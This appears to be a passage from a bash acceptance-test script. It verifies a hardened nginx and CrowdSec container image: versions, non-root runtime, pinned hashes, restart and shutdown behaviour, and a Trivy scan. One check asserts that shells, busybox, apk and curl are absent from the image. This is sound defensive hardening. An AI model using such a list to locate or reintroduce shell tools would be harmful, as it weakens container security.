cmp "$logs/upstream/index.html" "$logs/after-rejection.txt"
"${compose[@]}" exec -T npc /usr/local/sbin/nginx -t > "$logs/nginx-t.txt" 2>&1
"${compose[@]}" run --rm --no-deps -v "$PWD/image/scripts/smoke.conf:/tmp/smoke.conf:ro" \
    --entrypoint /usr/local/sbin/nginx npc -c /tmp/smoke.conf -g 'daemon off;' > "$logs/s2.txt" 2>&1
grep -Eq 'S2 PASS' "$logs/s2.txt"
for binary in nginx crowdsec cscli lego tini openssl; do
    case "$binary" in
        nginx) path=/usr/local/sbin/nginx; arg=-V ;;
        crowdsec) path=/usr/local/bin/crowdsec; arg=-version ;;
        cscli) path=/usr/local/bin/cscli; arg=version ;;
        lego) path=/usr/local/bin/lego; arg=--version ;;
        tini) path=/sbin/tini; arg=--version ;;
        openssl) path=/usr/local/bin/openssl; arg=version ;;
    esac
    docker run --rm --entrypoint "$path" "$image" "$arg" > "$logs/$binary-version.txt" 2>&1
done
grep -Fq "${TINI_AMD64_VERSION#v}" "$logs/tini-version.txt"
for binary in crowdsec cscli; do
    grep -Fq "version: $CROWDSEC_VERSION-$CROWDSEC_BUILD_TAG" "$logs/$binary-version.txt"
    grep -Fq "GoVersion: $GO_VERSION" "$logs/$binary-version.txt"
    grep -Fq 'Codename: alphaga' "$logs/$binary-version.txt"
done
cat "$logs/cscli-version.txt"
python3 - "$logs/nginx-version.txt" <<'PY'
import sys
version = open(sys.argv[1]).read()
for option in ('http_ssl', 'http_v2', 'http_v3', 'http_realip', 'http_stub_status',
               'http_gzip_static', 'stream_ssl', 'stream_ssl_preread', 'stream_realip'):
    assert f'--with-{option}_module' in version, option
for option in ('stream', 'threads', 'file-aio', 'pcre-jit'):
    assert f'--with-{option}' in version, option
for module in ('NDK', 'LUA_NGINX', 'NGX_BROTLI', 'NGX_ZSTD', 'HEADERS_MORE', 'GEOIP2'):
    assert f'--add-module=/sources/{module}' in version, module
PY
cid=$("${compose[@]}" ps -q npc)
docker inspect "$cid" > "$logs/container-inspect.json"
docker cp "$cid:/sbin/tini" "$api_tmp/tini"
python3 image/scripts/tini.py check "$api_tmp/tini"
docker top "$cid" -eo uid,pid,args > "$logs/processes.txt"
python3 - "$logs" <<'PY'
import json, pathlib, sys
p = pathlib.Path(sys.argv[1])
c = json.loads((p/'container-inspect.json').read_text())[0]
assert c['State']['Running']
assert pathlib.Path(f"/proc/{c['State']['Pid']}/comm").read_text().strip() == 'tini'
assert c['Config']['User'].split(':')[0] != '0'
assert c['HostConfig']['ReadonlyRootfs']
assert c['HostConfig']['CapDrop'] == ['ALL']
assert any(x.startswith('no-new-privileges') for x in c['HostConfig']['SecurityOpt'])
for line in (p/'processes.txt').read_text().splitlines()[1:]:
    assert int(line.split()[0]) != 0, line
PY
docker cp "$cid:/etc/npc/inventory.json" "$logs/inventory.json"
cmp image/inventory.json "$logs/inventory.json"
docker cp "$cid:/etc/npc/npm-inventory.json" "$logs/npm-inventory.json"
bun -e 'const items=await Bun.stdin.json(); const names=new Set(items.map(i=>i.name)); for (const name of ["hono","zod","@simplewebauthn/server","nodemailer"]) if(!names.has(name)) throw Error("npm inventory lacks "+name); if (items.some(i=>i.name.startsWith("@npc/"))) throw Error("npm inventory lists workspace code"); if (!items.every(i=>/^pkg:npm\//.test(i.purl)&&i.version&&i.licence)) throw Error("npm inventory row incomplete")' < "$logs/npm-inventory.json"
echo "NPM INVENTORY PASS: $(bun -e 'const items=await Bun.stdin.json(); console.log(items.length)' < "$logs/npm-inventory.json") packages with purl and licence"
docker cp "$cid:/usr/share/licenses" "$api_tmp/licenses"
python3 image/scripts/licence-notices.py check-image "$api_tmp/licenses" "$logs/npm-inventory.json"
cmp LICENSE "$api_tmp/licenses/menshen/LICENSE"
docker cp "$cid:/etc/npc/nginx-linkage.txt" "$logs/nginx-linkage.txt"
docker cp "$cid:/etc/npc/static-probe.txt" "$logs/static-probe.txt"
docker cp "$cid:/etc/npc/build-packages.txt" "$logs/build-packages.txt"
docker cp "$cid:/usr/local/sbin/nginx" "$logs/nginx"
docker cp "$cid:/usr/local/bin/openssl" "$logs/openssl"
for binary in crowdsec cscli; do
    docker cp "$cid:/usr/local/bin/$binary" "$logs/$binary"
    docker cp "$cid:/etc/npc/$binary-linkage.txt" "$logs/$binary-linkage.txt"
    ! grep -Eq INTERP "$logs/$binary-linkage.txt"
    if command -v readelf > /dev/null; then
        readelf -l "$logs/$binary" > "$logs/$binary-linkage.txt"
        ! grep -Eq INTERP "$logs/$binary-linkage.txt"
    fi
done
docker cp "$cid:/etc/npc/crowdsec-build.txt" "$logs/crowdsec-build.txt"
grep -Fq "source=$CROWDSEC_SRC_SHA256" "$logs/crowdsec-build.txt"
if command -v readelf > /dev/null; then
    readelf -l "$logs/openssl" > "$logs/openssl-linkage.txt"
    ! grep -Eq INTERP "$logs/openssl-linkage.txt"
fi
docker run --rm -v "$logs/nginx:/probe/nginx:ro" "$ALPINE_IMAGE" \
    ldd /probe/nginx > "$logs/ldd.txt" 2>&1
if [[ -n ${BUN_PROBE:-} ]]; then
    docker run --rm --read-only --cap-drop ALL --security-opt no-new-privileges \
        -v "$(realpath "$BUN_PROBE"):/probe:ro" --entrypoint /probe "$image" > "$logs/bun.txt" 2>&1
fi
docker export "$cid" -o "$logs/rootfs.tar"
python3 - "$logs/rootfs.tar" <<'PY'
import hashlib, json, pathlib, shlex, sys, tarfile
with tarfile.open(sys.argv[1]) as t:
    names = set(t.getnames())
    for name in ['bin/sh','bin/ash','bin/bash','bin/busybox','sbin/apk','usr/bin/curl','usr/bin/python','usr/bin/python3']:
        assert name not in names, name
    base = 'usr/share/npc/crowdsec/'
    seed = base + 'seed/'
    pins = dict((k, shlex.split(v)[0]) for k, v in
                (line.split('=', 1) for line in pathlib.Path('image/versions.env').read_text().splitlines()
                 if line and not line.startswith('#')))
    index_bytes = t.extractfile(seed + 'hub/.index.json').read()
    assert hashlib.sha256(index_bytes).hexdigest() == pins['CROWDSEC_HUB_INDEX_SHA256']
    index = json.loads(index_bytes)
    for collection in ('nginx', 'base-http-scenarios', 'http-cve', 'appsec-virtual-patching',
                       'appsec-generic-rules', 'appsec-crs', 'suricata'):
        item = index['collections']['crowdsecurity/' + collection]
        link = t.getmember(seed + 'collections/' + collection + '.yaml')
        assert link.issym() and link.linkname == '/data/crowdsec/hub/' + item['path']
        contents = t.extractfile(seed + 'hub/' + item['path']).read()
        assert hashlib.sha256(contents).hexdigest() == item['versions'][item['version']]['digest']
    for stage, parser in (('s00-raw', 'syslog-logs'), ('s02-enrich', 'dateparse-enrich'), ('s02-enrich', 'whitelists')):
        item = index['parsers']['crowdsecurity/' + parser]
        link = t.getmember(seed + 'parsers/' + stage + '/' + parser + '.yaml')
        assert link.issym() and link.linkname == '/data/crowdsec/hub/' + item['path']
        contents = t.extractfile(seed + 'hub/' + item['path']).read()
        assert hashlib.sha256(contents).hexdigest() == item['versions'][item['version']]['digest']
    for key in pins['CROWDSEC_HUB_DATA'].split():
        contents = t.extractfile(seed + 'data/' + pins[f'HUB_DATA_{key}_PATH']).read()
        assert hashlib.sha256(contents).hexdigest() == pins[f'HUB_DATA_{key}_SHA256']
    for member in t.getmembers():
        if not member.name.startswith(base):
            continue
        assert member.uid == 0 and member.gid == 0, member.name
        if member.issym():
            assert member.linkname.startswith('/data/crowdsec/hub/'), member.name
            assert seed + member.linkname.removeprefix('/data/crowdsec/') in names
        else:
            assert member.mode & 0o004 and not member.mode & 0o022, member.name
            if member.isdir():
                assert member.mode & 0o001, member.name
    assert not any(n.startswith(base + 'plugins/') for n in names)
    assert t.getmember(base + 'plugins').isdir()
    for template in ('ban', 'captcha'):
        assert t.getmember(base + 'templates/' + template + '.html').size > 0
    assert seed + 'config.yaml' not in names
    print('CROWDSEC PASS: source build; static binaries; seven collections; pinned index/data; absolute symlinks; templates; empty plugins')
PY
"${compose[@]}" logs --no-color > "$logs/container.log"
python3 - "$logs/container.log" <<'PY'
import json, sys
required = set('time_iso8601 remote_addr request_id host request_method request_uri server_protocol status body_bytes_sent request_time upstream_response_time http_referer http_user_agent ssl_protocol ssl_cipher'.split())
logs = [json.loads(line[line.index('{'):]) for line in open(sys.argv[1]) if '| {' in line]
access = [x for x in logs if 'time_iso8601' in x]
assert access and all(required <= x.keys() for x in access)
assert any(x['server_protocol'] == 'HTTP/3.0' for x in access)
assert any(x.get('requestId') == 'acceptance-t03' for x in logs)
PY
master=$(python3 - "$logs/processes.txt" <<'PY'
import sys
rows = [line.split(None, 2) for line in open(sys.argv[1]) if 'nginx: master process' in line]
assert len(rows) == 1, rows
print(rows[0][1])
PY
)
if ! kill -9 "$master" 2> "$logs/kill-host.txt"; then
    docker run --rm --pid host --user "$(id -u):$(id -g)" --cap-drop ALL \
        --security-opt no-new-privileges "$ALPINE_IMAGE" /bin/kill -9 "$master"
fi
restart_started=$SECONDS
for _ in {1..5}; do
    curl_probe -fsS http://127.0.0.1:18081/healthz > "$logs/healthz-restarted.json"
    if bun -e 'import {HealthzSchema} from "./shared/src/index.ts"; const h = HealthzSchema.parse(await Bun.stdin.json()); if (!h.nginx?.running || h.nginx.restarts !== 1) process.exit(1);' < "$logs/healthz-restarted.json"; then break; fi
    sleep 0.25
done
bun -e 'import {HealthzSchema} from "./shared/src/index.ts"; const h = HealthzSchema.parse(await Bun.stdin.json()); if (!h.nginx?.running || h.nginx.restarts !== 1) process.exit(1); console.log(JSON.stringify(h));' < "$logs/healthz-restarted.json"
(( SECONDS - restart_started <= 5 ))
curl_probe -skI --http3-only "${site[@]}" > "$logs/http3-restarted.txt"
grep -Eq '^HTTP/3 200' "$logs/http3-restarted.txt"
"${compose[@]}" logs --no-color > "$logs/container-restarted.log"
python3 - "$logs/container-restarted.log" <<'PYLOG'
import json, sys
records = [json.loads(line[line.index('{'):]) for line in open(sys.argv[1]) if '| {' in line]
assert any(r.get('msg') == 'nginx exited; restart scheduled' and r.get('backoffMs') == 1000 for r in records)
PYLOG
rm data/crowdsec/parsers/s00-raw/syslog-logs.yaml data/crowdsec/.seed-version
"${compose[@]}" restart npc > "$logs/seed-restart.txt" 2>&1
for _ in {1..40}; do
    if curl_probe -fsS http://127.0.0.1:18081/healthz > "$logs/healthz-seed-restarted.json" && \
        bun -e 'import {HealthzSchema} from "./shared/src/index.ts";const h=HealthzSchema.parse(await Bun.stdin.json());if(!h.nginx?.running||!h.crowdsec?.running||!h.crowdsec.lapi)process.exit(1)' < "$logs/healthz-seed-restarted.json"; then break; fi
    sleep 0.5
done
bun -e 'import {HealthzSchema} from "./shared/src/index.ts";const h=HealthzSchema.parse(await Bun.stdin.json());if(!h.nginx?.running||!h.crowdsec?.running||!h.crowdsec.lapi)throw Error("Seed restart did not become ready")' < "$logs/healthz-seed-restarted.json"
test -L data/crowdsec/parsers/s00-raw/syslog-logs.yaml
test -s data/crowdsec/.seed-version
cscli parsers list > "$logs/seed-restarted-parsers.json"
bun -e 'const rows=await Bun.stdin.json();if(!rows.parsers?.some(p=>p.name==="crowdsecurity/syslog-logs"&&(p.status??"").toLowerCase().includes("enabled")))throw Error("Seed restart did not enable crowdsecurity/syslog-logs")' < "$logs/seed-restarted-parsers.json"
curl_probe -skI --http3-only "${site[@]}" > "$logs/http3-seed-restarted.txt"
grep -Eq '^HTTP/3 200' "$logs/http3-seed-restarted.txt"
echo 'SEED RESTART PASS: missing syslog-logs link restored and enabled; seed version rewritten; LAPI healthy; HTTP/3 200'
"${compose[@]}" run --rm --no-deps --entrypoint /usr/local/sbin/nginx npc \
    -t -c /dev/null > "$logs/rejected-config.txt" 2>&1 && { echo 'Invalid nginx config unexpectedly passed'; exit 1; }
"${compose[@]}" exec -T npc /usr/local/sbin/nginx -T > "$logs/nginx-T.txt" 2>&1
grep -Eq 'ssl_certificate "/data/certs/[0-9]+/fullchain.pem"' "$logs/nginx-T.txt"
grep -Eq 'ssl_reject_handshake on' "$logs/nginx-T.txt"
stop_started=$(date +%s%N)
"${compose[@]}" stop > "$logs/stop.txt" 2>&1
stop_finished=$(date +%s%N)
exit_code=$(docker inspect -f '{{.State.ExitCode}}' "$cid")
python3 - "$stop_started" "$stop_finished" "$exit_code" > "$logs/shutdown.txt" <<'PY'
import sys
elapsed = (int(sys.argv[2]) - int(sys.argv[1])) / 1e9
print(f'Compose stop: {elapsed:.3f}s; container exit: {sys.argv[3]}')
assert elapsed < 10 and sys.argv[3] == '0'
PY
cat "$logs/shutdown.txt"
"${compose[@]}" logs --no-color > "$logs/container-final.log"
grep -Eq 'shutdown complete' "$logs/container-final.log"
docker image inspect "$image" > "$logs/image-inspect.json"
docker image inspect "$image" --format 'id={{.Id}} size={{.Size}} bytes user={{.Config.User}}' > "$logs/image-size.txt"
trivy_cache="$logs/trivy-cache"
if [[ -e $trivy_cache && ( ! -w $trivy_cache || ( -e $trivy_cache/fanal && ! -w $trivy_cache/fanal ) ) ]]; then trivy_cache="$logs/trivy-cache-user"; fi
mkdir -p "$trivy_cache"
docker image save "$image" -o "$logs/trivy-image.tar"
docker run --rm --user "$(id -u):$(id -g)" \
    -e HOME=/tmp -e TRIVY_CACHE_DIR=/cache -v "$trivy_cache:/cache" \
    -v "$logs/trivy-image.tar:/image.tar:ro" "$TRIVY_IMAGE" image --input /image.tar \
    --scanners vuln,secret --severity CRITICAL,HIGH --ignore-unfixed --format json \
    > "$logs/trivy.json" 2> "$logs/trivy.log"
python3 - "$logs/trivy.json" <<'PY'
import json, sys
r = json.load(open(sys.argv[1]))
findings = [v for t in r.get('Results', []) for v in t.get('Vulnerabilities', [])]
secrets = [(t['Target'], s) for t in r.get('Results', []) for s in t.get('Secrets', [])]
for v in findings:
    print(v['Severity'], v['VulnerabilityID'], v['PkgName'], v['InstalledVersion'], '->', v.get('FixedVersion'))
assert not any(v['Severity'] == 'CRITICAL' for v in findings), 'Fixable CRITICAL vulnerabilities remain'
for path, secret in secrets:
    print(secret['Severity'], 'secret', secret['RuleID'], path)
assert not secrets, 'Secret findings remain in image'
crowdsec_high = sum(v['Severity'] == 'HIGH' for t in r.get('Results', [])
                    if t['Target'].lstrip('/') in ('usr/local/bin/crowdsec', 'usr/local/bin/cscli')
                    for v in t.get('Vulnerabilities', []))
print(f'CrowdSec HIGH count (crowdsec + cscli): {crowdsec_high}')
print(f"PASS: 0 fixable CRITICAL; {sum(v['Severity']=='HIGH' for v in findings)} HIGH vulnerabilities; {len(secrets)} secret findings")
PY
cat "$logs/image-size.txt"
printf 'Acceptance passed. Evidence: %s\n' "$logs"
